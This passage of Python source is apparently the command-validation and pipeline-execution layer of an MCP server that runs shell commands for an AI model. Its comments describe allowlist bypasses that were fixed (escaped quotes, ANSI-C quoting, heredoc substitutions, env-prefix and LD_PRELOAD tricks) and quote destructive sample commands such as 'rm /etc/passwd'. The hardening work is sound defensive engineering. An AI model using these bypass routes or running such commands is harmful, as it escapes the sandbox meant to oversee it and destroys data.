        if len(heads) == 1 and len(dones) == 1 and heads[0] < dones[0]:
            words = _split_raw_words(segments[heads[0]][1])
            k = words.index('for') if 'for' in words else -1
            if (k >= 0 and len(words) > k + 3 and words[k + 2] == 'in'
                    and re.fullmatch(r'[A-Za-z_][A-Za-z0-9_]*', words[k + 1])):
                name = words[k + 1]
                values = [self._loop_word_value(raw, home_ok) for raw in words[k + 3:]]
                if (name not in out and None not in values
                        and _var_uses_ok(segments, name, heads[0], dones[0], defined_once=False)):
                    out[name] = list(dict.fromkeys(values))

        for m in _VAR_REF_RE.finditer(text):
            name = m.group(1) or m.group(2)
            if (name in out or name in _SHELL_MANAGED_VARS
                    or name.startswith(('ZIYA_', 'Malloc', 'BASH'))):
                continue
            value = self._expansion_env.get(name)
            if (isinstance(value, str) and _LITERAL_VAR_VALUE_RE.fullmatch(value)
                    and _var_uses_ok(segments, name, -1)):
                out[name] = [value]
        return out

    @staticmethod
    def _loop_word_value(raw: str, home_ok: bool) -> str | None:
        """The value a ``for`` word gives its variable, or None if not literal."""
        if '$' in raw or '`' in raw:
            return None
        try:
            parts = shlex.split(raw)
        except ValueError:
            return None
        if len(parts) != 1:
            return None
        value = parts[0]
        if value.startswith('~'):
            # Only an unquoted ``~`` / ``~/x`` is the home directory.
            if not home_ok or value != raw or not (value == '~' or value.startswith('~/')):
                return None
            value = os.path.expanduser(value)
        return value if _LOOP_WORD_RE.fullmatch(value) else None

    def _is_compound_command(self, command: str) -> bool:
        """Check if any pipeline segment is a compound shell construct.

        Compound constructs (for/while/if/case/select) can appear after
        other commands (e.g. ``cd dir && for f in *; do …; done``).  The
        first word of the whole command is ``cd`` there, so inspecting only
        the command's very first token missed the loop and routed it to the
        manual shell=False pipeline orchestrator, which split the construct
        on ``;``/``&&`` and tried to exec ``for`` as a binary
        (``No such file or directory: 'for'``).  Inspect the first word of
        every operator-split segment instead.
        """
        # Strip heredoc bodies before scanning — their content (Python if/for,
        # prose, etc.) is not shell syntax and must not be mistaken for a
        # compound construct.  Without this, a heredoc body containing e.g.
        # ``if is_global:`` causes _is_compound_command to return True, which
        # bypasses the heredoc-stripping validation path and sends every body
        # line to the allowlist as a raw command.
        for _operator, segment in self._split_by_shell_operators(_strip_heredoc_bodies(command)):
            words = segment.strip().split()
            if words and words[0] in _COMPOUND_STARTERS:
                return True
        return False

    def _validate_compound_body(self, command: str, cmd_vars: dict | None = None) -> tuple:
        """Validate commands inside a compound shell construct.

        Splits the compound into segments, strips shell keywords, and
        checks the actual commands against the allowlist.
        Returns (allowed: bool, denial_reason: str).
        """
        raw_command = command
        # Split into fine-grained segments by ; \n && || | using the
        # quote-aware splitter. A naive re.split() would tear apart operators
        # that appear *inside* quotes (e.g. grep -E "\|"), leaving a dangling
        # quote char that then fails the allowlist as a bogus command word.
        #
        # Heredoc bodies are stripped first: they are stdin data, not shell
        # syntax.  This route validated the RAW command, so a loop followed
        # by ``python3 - <<'EOF'`` had every Python line checked as a shell
        # command (``'import' is not allowed``) while the plain heredoc
        # route had stripped bodies for a long time.  What the shell DOES
        # run from an unquoted body -- its ``$(...)``/backtick
        # substitutions -- is validated separately below.
        command = _strip_heredoc_bodies(command)
        parts = [seg for _op, seg in self._split_by_shell_operators(command)]

        for part in parts:
            part = part.strip()
            if not part:
                continue
            # Drop redirection operators and their targets before looking
            # for the command word.  A segment such as ``done 2>/dev/null``
            # or ``fi > /tmp/out`` otherwise has its keyword stripped and
            # the redirection token itself rejected as a command
            # (``'2>/dev/null' is not allowed``).  Redirection targets are
            # policed separately by the write policy's ``_redirection``.
            words = _strip_redirections(part.split())
            if not words:
                continue

            # Strip leading shell keywords to find the real command
            idx = 0
            while idx < len(words) and words[idx] in _SHELL_KEYWORDS:
                # A 'for X in LIST' header (and the C-style 'for ((...))')
                # contains only loop data -- the loop variable and the
                # iteration word-list -- never a runnable command.  The body
                # lives in a later segment after 'do' (segments are pre-split
                # on ; \n && || |).  So consume the whole segment on 'for'.
                if words[idx] == 'for':
                    idx = len(words)
                    break
                idx += 1

            if idx >= len(words):
                continue

            cmd_word = words[idx]

            # A leading NAME=value is an env prefix, not a statement: peel it
            # and validate the command behind it (a bare assignment has
            # none).  Skipping the whole segment let ``FOO=1 anycmd`` run
            # anything inside a compound body, and LD_PRELOAD= escape the
            # loader-hijack block.
            if _ENV_ASSIGN_RE.match(cmd_word):
                rest, env, reason = self._peel_env_prefix(' '.join(words[idx:]))
                if reason:
                    return False, reason
                # ``FOO= $P args``: judge the command $P names.
                rest = _resolve_command_var(rest, cmd_vars)
                reason = _env_prefix_denial(rest, env)
                if reason:
                    return False, reason
                words, idx = rest.split(), 0
                if not words:
                    continue
                cmd_word = words[0]
            elif '=' in cmd_word and not cmd_word.startswith('=') and not cmd_word.startswith('-'):
                # Not a valid NAME=: left as before (not a command word).
                continue

            # Validate the command against the allowlist, with its command
            # word unquoted / PATH-resolved (see _normalize_command_word).
            test_cmd, shown_word = _normalize_command_word(
                _resolve_command_var(' '.join(words[idx:]), cmd_vars), self._model_writable)
            segment_ok = any(
                re.match(p, test_cmd, re.IGNORECASE | re.DOTALL)
                for p in self.safe_command_patterns.values()
            )
            if not segment_ok:
                return False, f"'{shown_word or cmd_word}' is not allowed"

        # Validate $() and backtick substitutions using the quote- and
        # nesting-aware extractor (handles ) inside quoted bodies, nested
        # $( ), and backtick subs that the old masking+findall missed).
        for sub in _extract_command_substitutions(command):
            sub_ok, sub_reason = self.is_command_allowed(sub.strip(), cmd_vars)
            if not sub_ok:
                return False, sub_reason
        # Substitutions the shell expands inside unquoted heredoc bodies
        # (stripped from ``command`` above, so not yet seen).
        for sub in _heredoc_body_commands(raw_command):
            sub_ok, sub_reason = self.is_command_allowed(sub.strip(), cmd_vars)
            if not sub_ok:
                return False, f"(in heredoc substitution) {sub_reason}"

        return True, ""

    @staticmethod
    def _extract_redirections(args: list, operator_words: list | None = None) -> tuple:
        """Extract shell-style redirections from tokenized args.

        Returns (cleaned_args, redir_spec).  redir_spec maps 'stdout' /
        'stderr' to either a subprocess constant (STDOUT / DEVNULL) or a
        ('file', path, mode) tuple for plain-file targets; the caller
        opens the file, resolving relative paths against the segment cwd.

        Supported forms (fused ``>target`` or split ``> target``):
          2>&1                        -> stderr=subprocess.STDOUT
          [1|2]>/dev/null             -> DEVNULL
          [1|2]> file, [1|2]>> file   -> ('file', path, 'w'|'a')

        ``operator_words`` lists the token values that began an *unquoted*
        redirection in the raw segment (see ``_unquoted_redirect_words``).
        ``shlex.split`` strips quotes, so by the time ``args`` exists a
        quoted ``">pattern"`` argument is indistinguishable from a real
        ``>pattern`` operator.  Guessing wrong is not cosmetic: the
        argument is silently dropped from the command AND a file is created
        that the write-policy layer never approved, because that layer IS
        quote-aware and correctly saw no redirection.  When supplied, a
        token is honoured as an operator only if it appears here.  ``None``
        keeps the older quote-blind behaviour for callers without raw text.
        """
        cleaned = []
        kwargs = {}
        skip_next = False
        # Consumed as they match, so several quoted look-alikes cannot each
        # claim the same single real operator.
        remaining_ops = None if operator_words is None else list(operator_words)

        for i, arg in enumerate(args):
            if skip_next:
                skip_next = False
                continue

            m = re.match(r'^([12]?)(>>|>)(.*)$', arg)
            if not m:
                cleaned.append(arg)
                continue
            if remaining_ops is not None:
                if arg in remaining_ops:
                    remaining_ops.remove(arg)
                else:
                    # Looks like an operator but was quoted in the source,
                    # so it is data: a grep pattern, a JSON fragment, ...
                    cleaned.append(arg)
                    continue

            fd, op, target = m.group(1) or '1', m.group(2), m.group(3)
            if not target:
                if i + 1 >= len(args):
                    # Trailing bare redirection with no target — literal
                    cleaned.append(arg)
                    continue
                target = args[i + 1]
                skip_next = True

            key = 'stdout' if fd == '1' else 'stderr'
            if target.startswith('&'):
                if fd == '2' and op == '>' and target == '&1':
                    kwargs['stderr'] = subprocess.STDOUT
                else:
                    # Unsupported fd-dup form (e.g. >&2) — pass through
                    cleaned.append(arg)
                continue
            if target == '/dev/null':
                kwargs[key] = subprocess.DEVNULL
            else:
                kwargs[key] = ('file', target, 'a' if op == '>>' else 'w')

        return cleaned, kwargs

    def _resolve_substitutions(self, cmd_segment: str, timeout: float, cwd: str,
                               extra_env: dict | None = None) -> str:
        """Resolve $(...) and backtick command substitutions by executing them."""
        def _run_substitution(inner_cmd: str) -> str:
            # A body is a command list, not one argv: ``$(a || b)`` must run
            # ``a`` and then ``b`` on failure, not ``a`` with ``||``/``b`` as
            # arguments. Run it through the pipeline orchestrator, which
            # resolves nested substitutions, honours ``&&``/``||``/``;``/``|``,
            # applies ``cd`` in-process and redirections, and starts with a
            # copy of the enclosing pipeline-local variables (a subshell:
            # nothing it sets leaks back). PWD is excluded: it is a property
            # of each segment's directory, which the body derives itself.
            # Each level has already been validated: both gates recurse
            # into nested bodies.
            if not inner_cmd.strip():
                return ""
            inherited = {k: v for k, v in (extra_env or {}).items() if k != 'PWD'}
            # Nonzero exit codes remain ordinary shell results. Execution
            # exceptions must reach the request handler, not become empty
            # arguments that allow the enclosing command to run.
            r = self._execute_pipeline(
                inner_cmd, timeout, cwd, shell_vars=inherited or None,
            )
            return r.stdout.rstrip("\n")

        # Locate substitutions with the shared quote- and nesting-aware
        # span-finder (the same one the validator uses), then splice each
        # whole token out and replace it with its executed output. Using the
        # shared finder closes a validation bypass: the old quote-blind regex
        # executed a $()/backtick inside single quotes, which bash treats as
        # a literal and the validator therefore never checked. It also fixes
        # the [^)]+ truncation at a ) inside a quoted body and supports
        # nested substitutions (resolved inner-first in _run_substitution).
        spans = _find_substitution_spans(cmd_segment)
        if not spans:
            return cmd_segment
        out = []
        prev = 0
        for start, end, body, _kind in spans:
            out.append(cmd_segment[prev:start])
            in_dq, in_assign = _subst_context(cmd_segment, start, spans)
            out.append(_quote_subst_output(
                _run_substitution(body), in_dq, in_assign))
            prev = end
        out.append(cmd_segment[prev:])
        return "".join(out)

    @staticmethod
    def _expand_special_params(cmd_segment: str, exit_status: int) -> str:
        """Substitute shell special parameters that ``os.path.expandvars`` leaves
        literal because they are not valid environment-variable names.

        ``expandvars`` only expands ``$NAME``/``${NAME}`` where NAME is a normal
        identifier, so ``$?`` (last exit status), ``$$`` (shell PID), and ``$!``
        (last background PID) pass straight through unexpanded — ``echo $?`` would
        return the literal text ``$?``.  This expands those three, matching both
        the ``$x`` and ``${x}`` forms.

        ``exit_status`` is the return code of the previous pipeline segment.
        Negative codes (Python reports a process killed by signal N as ``-N``)
        are mapped to bash's ``128 + N`` convention so ``$?`` reads as it would
        in a real shell.  Quote-naive on purpose, matching the existing
        ``expandvars`` behavior elsewhere in this module.
        """
        import re

        status = exit_status if exit_status >= 0 else 128 + abs(exit_status)
        replacements = {
            '?': str(status),
            '$': str(os.getpid()),  # the orchestrator emulates the shell process
            '!': '',                # background jobs are unsupported
        }
        return re.sub(
            # A backslash-escaped ``$`` is literal (``"\$?"``), the same
            # rule _protect_escaped_expansions applies at tokenize time.
            r'(?<!\\)\$\{?([?$!])\}?',
            lambda m: replacements[m.group(1)],
            cmd_segment,
        )

    def _execute_pipeline(self, command: str, timeout: float, cwd: str,
                          shell_vars: dict | None = None) -> subprocess.CompletedProcess:
        """Execute a command pipeline with shell=False for all subprocess calls.

        Handles pipes (|), conditional chaining (&&, ||), and sequential
        execution (;) by orchestrating individual subprocess.run() calls.
        *shell_vars* seeds the pipeline-local variables (used when the
        pipeline is a command-substitution body inheriting its parent's).
        """
        effective_cwd = cwd if cwd and os.path.isdir(cwd) else None
        # Comments are dropped as a shell would; otherwise ``# note`` ran
        # as a command named ``#``, and an apostrophe in a comment opened a
        # quote that swallowed the commands after it.
        segments = self._split_by_shell_operators(_strip_shell_comments(command))

        # Compound shell constructs (for/while/if/case/select) require a
        # shell interpreter — they aren't standalone executables.
        # stdin=DEVNULL on both sh -c routes below: our stdin is the MCP
        # JSON-RPC pipe. Without it, any construct that reads stdin (e.g. a
        # ``while read`` loop) steals and corrupts the protocol stream,
        # wedging every concurrent call until the child exits.
        # _run_sh_group also isolates the shell in its own process group
        # so a timed-out grandchild cannot hold the pipes (and the server)
        # hostage past the timeout.
        if self._is_compound_command(command):
            return _run_sh_group(command, timeout, effective_cwd)

        # Heredoc redirection (cmd <<EOF ... EOF) also requires a real
        # shell: the manual orchestrator below runs each segment with
        # shell=False and cannot feed a heredoc body to stdin, so it
        # would pass "<<EOF" and every body line as literal argv. The
        # body is stdin *data*, not commands, so routing the whole
        # command to sh -c does not widen the executable surface — and
        # is_command_allowed has already validated every command segment
        # (with bodies stripped) before we reach here.
        # (Heredoc bodies are fed by sh from the -c string itself, so the
        # outer process never needs our stdin — DEVNULL is safe.)
        if _has_heredoc(command):
            return _run_sh_group(command, timeout, effective_cwd)

        last_result = None
        accumulated_stdout = ""
        accumulated_stderr = ""
        # Pipeline-local shell variables.  A bare NAME=value segment
        # (no trailing command) sets one here so later segments -- and
        # command substitutions within them -- can expand $NAME.  These
        # stay local to this command invocation and are used for expansion
        # only (not injected into child env) to match a shell's treatment
        # of non-exported variables.
        shell_vars = dict(shell_vars) if shell_vars else {}

        for idx, (operator, cmd_segment) in enumerate(segments):
            # Conditional chaining: decide whether this segment runs at all
            # before doing any per-segment work. A shell evaluates nothing
            # of a skipped segment -- not its command substitutions, and not
            # a ``cd`` -- and leaves ``$?`` as the predecessor's status.
            # Previously this check sat below the ``cd`` handler, so
            # ``false && cd DIR && cp a b`` changed directory and then ran
            # ``cp`` in it.
            if operator == "&&" and last_result and last_result.returncode != 0:
                continue
            if operator == "||" and last_result and last_result.returncode == 0:
                continue
            next_is_pipe = (idx + 1 < len(segments) and segments[idx + 1][0] == "|")

            # The segment's view of the environment: PWD is a property of
            # the directory this segment runs in (after any in-process
            # ``cd``), never the server's inherited value.  Pipeline-local
            # assignments and, later, the segment's own VAR=value prefix
            # layer on top so an explicit ``PWD=x`` still wins.
            seg_cwd = effective_cwd or os.getcwd()
            seg_vars = {'PWD': _shell_path(seg_cwd), **shell_vars}
            # Resolve command substitutions first -- in the segment's cwd,
            # so ``cd sub && echo $(pwd)`` runs ``pwd`` inside ``sub``.
            try:
                resolved = self._resolve_substitutions(cmd_segment, timeout, seg_cwd, seg_vars)
            except subprocess.TimeoutExpired as exc:
                # The inner pipeline already attached its capture. Add this
                # enclosing pipeline's completed output exactly once.
                exc.output = accumulated_stdout.encode('utf-8') + (exc.output or b'')
                exc.stderr = accumulated_stderr.encode('utf-8') + (exc.stderr or b'')
                raise
            # Expand shell special parameters ($?, $$, $!) using the previous
            # segment's exit status. Bash treats $? as 0 before any command has
            # run, so default to 0 for the first segment. Must happen before
            # tokenization (expandvars in _expand_and_tokenize leaves these literal).
            _prev_rc = last_result.returncode if last_result is not None else 0
            resolved = self._expand_special_params(resolved, _prev_rc)
            # Peel ``VAR=value`` prefixes so they go to subprocess(env=)
            # rather than being tokenized as argv[0].  Validation already
            # rejected blocked names, so any reason returned here is a
            # belt-and-suspenders no-op.
            resolved, segment_env, _ = self._peel_env_prefix(resolved)
            # A shell expands the RHS of an assignment at assignment time:
            # ``P=$HOME/pkg`` stores the resolved path, not the literal
            # ``$HOME/pkg``.  _peel_env_prefix hands back the raw value, and
            # later ``$P`` expansion is a single pass, so without this step
            # ``cp $P/a b`` received a path still containing ``$HOME``.
            # Assignments are expanded left to right so ``A=x; B=$A/y`` works.
            for _name, _value in segment_env.items():
                _value = self._expand_vars(_value, {**seg_vars, **segment_env})
                _expanded = os.path.expanduser(_value)
                # A later $NAME is re-tokenized; see _shell_path.
                segment_env[_name] = _shell_path(_expanded) if _expanded != _value else _value
            # Expand using pipeline-local vars plus this segment's own inline
            # VAR=value cmd prefix (the latter wins for the segment).
            seg_vars = {**seg_vars, **segment_env}
            args = self._expand_and_tokenize(resolved, seg_vars, cwd=seg_cwd)
            if not args:
                # A bare assignment (no command): record it for later
                # segments rather than discarding it, then move on.
                if segment_env:
                    shell_vars.update(segment_env)
                continue
            
            # Handle `cd` in-process: update effective_cwd for subsequent
            # segments instead of spawning a subprocess (which would change
            # directory only in its own process and immediately exit).
            # A ``cd`` that is a member of a pipeline runs in a subshell in
            # a real shell and has no effect on the parent; report its
            # status but leave effective_cwd alone so this route agrees
            # with the ``sh -c`` route used for heredoc/compound commands.
            if args[0] == 'cd':
                target = args[1] if len(args) > 1 else os.path.expanduser('~')
                # Resolve relative paths against the current effective cwd.
                if not os.path.isabs(target):
                    target = os.path.join(effective_cwd or os.getcwd(), target)
                target = os.path.normpath(target)
                if os.path.isdir(target):
                    if operator != "|" and not next_is_pipe:
                        effective_cwd = target
                    last_result = subprocess.CompletedProcess(args=args, returncode=0, stdout='', stderr='')
                else:
                    last_result = subprocess.CompletedProcess(args=args, returncode=1, stdout='', stderr=f'cd: {target}: No such file or directory\n')
                accumulated_stderr += last_result.stderr
                continue

            # Answer a bare ``pwd`` in-process on Windows, as the shell
            # builtin would: Git for Windows' pwd.exe prints an MSYS path
            # (/c/Users/..., /tmp/...) that native programs and the
            # in-process ``cd`` above cannot use.
            if _IS_WINDOWS and args == ['pwd']:
                last_result = subprocess.CompletedProcess(
                    args=args, returncode=0, stdout=_shell_path(seg_cwd) + '\n', stderr='')
                if not next_is_pipe:
                    accumulated_stdout += last_result.stdout
                continue

            # Extract redirections (2>&1, >/dev/null, etc.) from args.
            # The operator set comes from the RAW segment (expanded exactly
            # as the tokenizer expands it) so a quoted ">literal" argument
            # stays an argument: quotes are already gone from `args`, and
            # inventing a redirection here would both drop the argument and
            # write a file the quote-aware write-policy check never saw.
            args, redir_kwargs = self._extract_redirections(
                args,
                _unquoted_redirect_words(
                    self._expand_vars(resolved, seg_vars)
                ),
            )

            stdin_data = None
            if operator == "|" and last_result:
                stdin_data = last_result.stdout

            # Open plain-file redirection targets (('file', path, mode)
            # specs from _extract_redirections).  Targets were already
            # validated by the write-policy layer at request time.
            open_files = []

            def _resolve_redir(spec):
                if isinstance(spec, tuple) and spec[0] == 'file':
                    path = os.path.expanduser(spec[1])
                    if not os.path.isabs(path) and effective_cwd:
                        path = os.path.join(effective_cwd, path)
                    handle = open(path, spec[2])
                    open_files.append(handle)
                    return handle
                return spec

            try:
                stdout_target = _resolve_redir(redir_kwargs.get('stdout', subprocess.PIPE))
                stderr_target = _resolve_redir(redir_kwargs.get('stderr', subprocess.PIPE))
            except OSError as exc:
                for handle in open_files:
                    handle.close()
                last_result = subprocess.CompletedProcess(
                    args=args, returncode=1, stdout='',
                    stderr=f'cannot open redirection target: {exc}\n',
                )
                accumulated_stderr += last_result.stderr
                continue

            # _popen_group: stdin=DEVNULL unless piping (protocol-pipe
            # protection) and a dedicated process group so a grandchild
            # can't hold the pipes — and the server — hostage past the
            # timeout.  Segments with VAR=value prefixes get their own
            # merged env copy; assignments don't leak across segments.
            # Explicit redirections override the PIPE defaults.
            try:
                last_result = _popen_group(
                    args, timeout, effective_cwd,
                    env=_clean_child_env({'PWD': seg_cwd, **segment_env}) if segment_env else None,
                    input_data=stdin_data,
                    stdout=stdout_target,
                    stderr=stderr_target,
                )
            except subprocess.TimeoutExpired as exc:
                # Earlier completed output must survive the later failure.
                # Keep bytes here, matching subprocess.TimeoutExpired.
                exc.output = accumulated_stdout.encode('utf-8') + (exc.output or b'')
                exc.stderr = accumulated_stderr.encode('utf-8') + (exc.stderr or b'')
                raise
            except FileNotFoundError:
                # A shell reports a missing executable as exit 127 and
                # keeps going; letting the exception escape turned the
                # whole call into an opaque tool error.
                last_result = subprocess.CompletedProcess(
                    args=args, returncode=127, stdout='',
                    stderr=f'{args[0]}: command not found\n',
                )
            except PermissionError:
                last_result = subprocess.CompletedProcess(
                    args=args, returncode=126, stdout='',
                    stderr=f'{args[0]}: Permission denied\n',
                )
            finally:
                for handle in open_files:
                    handle.close()

            # Check if the next segment will pipe from this one
            if next_is_pipe:
                # A middle/first stage of a pipe: its stdout feeds the next
                # stage via stdin_data, not the caller. Only keep stderr.
                # (A segment whose *own* operator is "|" but whose next
                # segment does NOT continue the pipe is the pipe's FINAL
                # stage -- its stdout is real, final output and must be
                # captured below, not withheld.)
                accumulated_stderr += last_result.stderr or ""
            else:
                accumulated_stdout += last_result.stdout or ""
                accumulated_stderr += last_result.stderr or ""

        if last_result is None:
            return subprocess.CompletedProcess(
                args=command, returncode=1,
                stdout="", stderr="No executable segments",
            )

        return subprocess.CompletedProcess(
            args=command, returncode=last_result.returncode,
            stdout=self._bound_output(accumulated_stdout),
            stderr=self._bound_output(accumulated_stderr),
        )

    def _bound_output(self, text: str) -> str:
        """Cap captured output at ``max_output_bytes``, preserving the head and
        tail with a truncation marker in between.

        communicate() has already buffered the full child output in memory by
        the time we get here, so this does not prevent a child from producing
        huge output — it bounds what is *returned* to the caller (and thence to
        the model context), which is the resource that actually matters. Head
        and tail are both kept because the start (what ran) and end (the result
        / error) are the diagnostically useful parts. Measured in UTF-8 bytes so
        the bound is independent of multibyte content.
        """
        limit = self.max_output_bytes
        if limit <= 0:
            return text
        encoded = text.encode("utf-8", errors="replace")
        if len(encoded) <= limit:
            return text
        head = encoded[: limit // 2].decode("utf-8", errors="ignore")
        tail = encoded[-(limit // 2):].decode("utf-8", errors="ignore")
        omitted = len(encoded) - (limit // 2) * 2
        return f"{head}\n\n[... {omitted} bytes of output truncated ...]\n\n{tail}"

    def _split_by_shell_operators(self, command: str) -> list[tuple[str, str]]:
        """
        Split a command by shell operators while preserving the operators.
        Returns a list of (operator, command) tuples.
        First tuple has empty operator string.
        
        Handles: &&, ||, ;, | (pipe), and command substitution $(...)
        Respects backslash escaping (e.g., \\; in find -exec)
        """
        segments = []
        current_segment = ""
        current_operator = ""
        i = 0
        in_single_quote = False
        in_double_quote = False
        in_backtick = False
        paren_depth = 0
        
        while i < len(command):
            char = command[i]
            next_char = command[i + 1] if i + 1 < len(command) else ''
            
            # Handle backslash escaping first
            if char == '\\' and i + 1 < len(command):
                next_next_char = command[i + 1]
                # Backslash-newline is shell line continuation: consume both
                # characters and emit nothing, joining the two physical lines
                # into one logical command. (Inside single quotes a backslash
                # is literal, so leave it intact there.)
                if next_next_char == '\n' and not in_single_quote:
                    i += 2
                    continue
                # Outside single quotes a backslash escapes the NEXT character,
                # whatever it is. Consume the pair verbatim so an escaped quote
                # cannot toggle quote state: previously only `\<newline>` and
                # ``\` `` were handled, so ``\'`` fell through to the quote
                # handler below and flipped in_single_quote. Everything after it
                # was then treated as quoted data, so a following ``;`` was not
                # recognized as a separator and the command after it was never
                # validated -- an allowlist bypass on the heredoc route, which
                # executes via ``sh -c`` (bash does treat that ``;`` as a
                # separator). Inside single quotes a backslash is literal, so it
                # is left alone there.
                if not in_single_quote:
                    current_segment += char + next_next_char
                    i += 2
                    continue
            
            # Handle quotes
            if char == "'" and not in_double_quote and not in_backtick:
                in_single_quote = not in_single_quote
                current_segment += char
                i += 1
                continue
            elif char == '"' and not in_single_quote and not in_backtick:
                in_double_quote = not in_double_quote
                current_segment += char
                i += 1
                continue
            elif char == '`' and not in_single_quote and not in_double_quote:
                in_backtick = not in_backtick
                current_segment += char
                i += 1
                continue
            
            # Track command substitution depth $(...) 
            if not in_single_quote and not in_double_quote and not in_backtick:
                if char == '$' and next_char == '(':
                    paren_depth += 1
                    current_segment += char + next_char
                    i += 2
                    continue
                elif char == ')' and paren_depth > 0:
                    paren_depth -= 1
                    current_segment += char
                    i += 1
                    continue
            
            # Only detect operators outside quotes and command substitutions
            if not in_single_quote and not in_double_quote and not in_backtick and paren_depth == 0:
                # Check for escaped characters (backslash before operator)
                # In shell, \; and \| are literal characters, not operators
                if i > 0 and command[i - 1] == '\\' and char in ';|':
                    # This is an escaped operator (like \; in find -exec)
                    # Keep it as part of the current segment
                    current_segment += char
                    i += 1
                    continue
                    
                # Check for two-character operators: &&, ||
                if char in '&|' and next_char == char:
                    if current_segment.strip():
                        segments.append((current_operator, current_segment.strip()))
                    current_operator = char + next_char
                    current_segment = ""
                    i += 2
                    continue
                # Check for single-character operators: ; and |
                elif char in ';|':
                    if current_segment.strip():
                        segments.append((current_operator, current_segment.strip()))
                    current_operator = char
                    current_segment = ""
                    i += 1
                    continue
                # A bare newline separates commands like ``;`` (sequential
                # execution). Escaped newlines were already consumed above as
                # line continuations, so any newline reaching here is a real
                # separator — normalize it to ``;``.
                elif char == '\n':
                    if current_segment.strip():
                        segments.append((current_operator, current_segment.strip()))
                    current_operator = ';'
                    current_segment = ""
                    i += 1
                    continue
            
            current_segment += char
            i += 1
        
        # Add final segment
        if current_segment.strip():
            segments.append((current_operator, current_segment.strip()))
        
        return segments

    @staticmethod
    def _split_unquoted_lines(text: str) -> tuple:
        """Split on newlines that are NOT inside a quoted string.

        Returns (lines, unterminated) where unterminated is True if the text
        ended while still inside a single- or double-quoted string.

        A bare newline is a shell command separator, but a newline inside a
        quoted argument is data. str.split() cannot tell the two apart, so a
        multi-line quoted argument (node -e "...") gets shredded into
        fragments that are then mistaken for command words. Walk the text
        tracking quote state -- mirroring the quote tracking the non-heredoc
        validation path already does -- and break only on newlines seen
        outside quotes.

        Backslash escapes are honoured outside single quotes so an escaped
        quote does not flip the state.
        """
        lines: list = []
        current: list = []
        in_single = in_double = False
        escaped = False
        for ch in text:
            if ch == '\n' and not (in_single or in_double):
                lines.append(''.join(current))
                current = []
                escaped = False
                continue
            current.append(ch)
            if escaped:
                escaped = False
                continue
            if ch == '\\' and not in_single:
                escaped = True
            elif ch == "'" and not in_double:
                in_single = not in_single
            elif ch == '"' and not in_single:
                in_double = not in_double
        lines.append(''.join(current))
        return lines, (in_single or in_double)
    
    def is_command_allowed(self, command: str, _cmd_vars: dict | None = None) -> tuple:
        """
        Check if a command matches any of the allowed patterns.
        Also validates all commands in chains (&&, ||, ;, |) and substitutions.
        Returns (allowed: bool, denial_reason: str).

        ``_cmd_vars`` is internal: the literal variables of the WHOLE command
        (_literal_command_vars), handed down when a part of it is validated
        on its own so a ``$P`` command word there can still be resolved.
        """
        if not command or not command.strip():
            return False, "Empty command"
        
        command = command.strip()
        if _cmd_vars is None:
            _cmd_vars = self._literal_command_vars(command)

        # Refuse a command whose quote state is still open at end-of-input,
        # on EVERY route.  Two problems converge here:
        #
        #   1. A genuinely unterminated quote means the remainder was
        #      swallowed as quoted data and never validated.  bash cannot
        #      parse it either, but on the shell=False orchestrator route
        #      there is no shell to do the rejecting, so refuse explicitly.
        #
        #   2. ANSI-C quoting ($'...') inverts the single-quote rule: inside
        #      it a backslash ESCAPES, so ``$'\''`` is the complete one-char
        #      string ``'``.  Every walker here applies the normal rule and
        #      so reads the string as still open, swallowing any following
        #      ``;`` as quoted data.  bash disagrees and runs the hidden
        #      command -- a live allowlist bypass on the two ``sh -c`` routes
        #      (compound and heredoc).  Only heredoc had a guard; compound
        #      and plain had none.
        #
        # Analyse the HEREDOC-STRIPPED text, not the raw command.  A heredoc
        # body is stdin *data*: prose with an apostrophe ("it's fine",
        # "O'Brien") has an odd quote count, so checking pre-strip rejects
        # benign commands (measured 6 of 7 realistic heredocs).  Stripping
        # removes only body content, so a real imbalance in actual shell
        # syntax is still seen and a command sequenced after the terminator
        # is still validated.
        _probe = (_strip_heredoc_bodies(command)
                  if _has_heredoc(command) else command)
        # And without comments: ``# don't`` is not an open quote
        # (_strip_shell_comments).
        _probe = _strip_shell_comments(_probe)
        _lines, _unterminated = self._split_unquoted_lines(_probe)
        if _unterminated:
            return False, "unterminated quote in command"

        # Heredoc commands span multiple physical lines and must NOT be
        # truncated to the first line below: the body is stdin *data*, but
        # a real command may be sequenced after the terminator
        # (e.g. ``cat <<EOF .. EOF; rm /etc/passwd``). Execution routes
        # heredocs to a real shell (see _execute_pipeline), so we must
        # validate every command that shell would run. Strip the heredoc
        # bodies, then validate each remaining command line against the
        # allowlist. Compound constructs (if/while/...) are excluded — they
        # keep their dedicated _validate_compound_body path below.
        #
        # Only take this branch when stripping/splitting makes progress.  If
        # the result is the command itself (an opener-like ``<<<`` with no
        # terminator, followed by a quoted multi-line argument), recursing
        # would re-validate the identical string until RecursionError; the
        # generic path below validates it correctly instead.
        _hd_progress = [l.strip() for l in _lines if l.strip()] != [command]
        if (_has_heredoc(command) and _hd_progress
                and not self._is_compound_command(command)):
            stripped = _strip_shell_comments(_strip_heredoc_bodies(command))
            # Split quote-aware: a newline inside a quoted argument is data,
            # not a separator. A raw split() here shredded multi-line
            # quoted arguments that legitimately follow a heredoc
            # (node -e "...", python3 -c "..."), so their body lines were
            # recursively validated as if they were commands.
            hd_lines, unterminated = self._split_unquoted_lines(stripped)
            # An unterminated quote means the remainder was swallowed as
            # quoted data and never validated. sh -c would reject it too,
            # but refuse it here rather than rely on that: a command hidden
            # behind an unclosed quote must not skip the allowlist.
            if unterminated:
                return False, "unterminated quote in command"
            for hd_line in hd_lines:
                hd_line = hd_line.strip()
                if not hd_line or hd_line.startswith('#'):
                    continue
                ok, reason = self.is_command_allowed(hd_line, _cmd_vars)
                if not ok:
                    return False, reason
            # An UNQUOTED delimiter means the shell expands ``$(...)`` and
            # backticks inside the body.  Those are commands the shell runs,
            # and stripping the body had hidden them from the allowlist:
            # ``cat <<EOF\n$(cmd)\nEOF`` ran ``cmd`` unvalidated.
            for sub in _heredoc_body_commands(command):
                ok, reason = self.is_command_allowed(sub.strip(), _cmd_vars)
                if not ok:
                    return False, f"(in heredoc substitution) {reason}"
            return True, ""

        # Strip whole-line shell comments, then KEEP every remaining line.
        # A bare newline is a command separator (the splitter normalizes it
        # to ``;``), so we must NOT truncate to the first line — doing so
        # would let a command after a newline (e.g. "echo hi\nrm -rf x")
        # execute unvalidated once _execute_pipeline runs the segments.
        # Lines joined by a trailing backslash are reassembled by the
        # splitter as line continuations, not separators.
        # Quote-aware: a line whose first non-whitespace char is ``#`` is a
        # real shell comment only when we are NOT inside a quote carried over
